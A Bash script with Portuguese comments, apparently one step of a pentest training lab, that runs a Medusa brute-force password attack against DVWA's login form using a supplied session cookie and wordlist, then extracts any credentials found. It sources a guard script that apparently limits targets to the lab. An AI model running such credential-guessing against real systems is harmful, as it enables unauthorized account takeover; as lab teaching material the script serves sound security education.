#!/usr/bin/env bash
# Etapa 3 - Automação de tentativas no formulário de Brute Force do DVWA.
# Pré-requisito: logar no DVWA pelo navegador, ajustar o nível para "low"
# e copiar o valor do cookie PHPSESSID (DevTools > Application > Cookies).
#
# Uso: ./03_dvwa_web.sh <IP_ALVO> <PHPSESSID>
set -e
TARGET="$1"
SESSID="$2"
source "$(dirname "$0")/lab_guard.sh" "$TARGET"
WL="$(dirname "$0")/../wordlists"

if [[ -z "$SESSID" ]]; then
  echo "[!] Informe o PHPSESSID. Ex.: $0 192.168.56.101 abc123..." >&2
  exit 1
fi

mkdir -p evidencias
medusa -h "$TARGET" \
       -u admin \
       -P "$WL/passwords.txt" \
       -M web-form \
       -m FORM:"dvwa/vulnerabilities/brute/" \
       -m FORM-DATA:"get?username=&password=&Login=Login" \
       -m DENY-SIGNAL:"incorrect" \
       -m CUSTOM-HEADER:"Cookie: security=low; PHPSESSID=${SESSID}" \
       -t 4 -f \
       -O evidencias/medusa_dvwa.log

echo "[+] Credenciais encontradas:"
grep "ACCOUNT FOUND" evidencias/medusa_dvwa.log || echo "    nenhuma"
